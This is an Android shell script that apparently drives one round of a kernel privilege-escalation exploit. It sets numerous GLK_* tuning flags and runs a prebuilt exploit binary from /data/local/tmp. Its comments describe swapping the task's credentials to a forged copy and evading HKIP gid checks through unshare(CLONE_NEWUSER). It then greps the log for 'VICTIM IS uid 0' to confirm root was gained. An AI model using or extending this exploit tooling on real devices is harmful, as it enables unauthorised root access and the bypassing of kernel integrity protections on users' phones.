#!/system/bin/sh
# Round 98: swap task->cred to the payload-page cred copy, whose gid fields are
# forced to 2000 (GLK_FAKE_GID) so HKIP's gid branch cannot fire, while the uid
# allowlist bit is lit by unshare(CLONE_NEWUSER).
BIN=/data/local/tmp/glkML
LOG=/data/local/tmp/l5_r100.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_FAKE_GID=2000
export GLK_TARGET_PAGE_OFF=1080
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round98 verdicts ==="
grep -a "cred copy" $LOG | tail -3
grep -a "L5 unshare:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG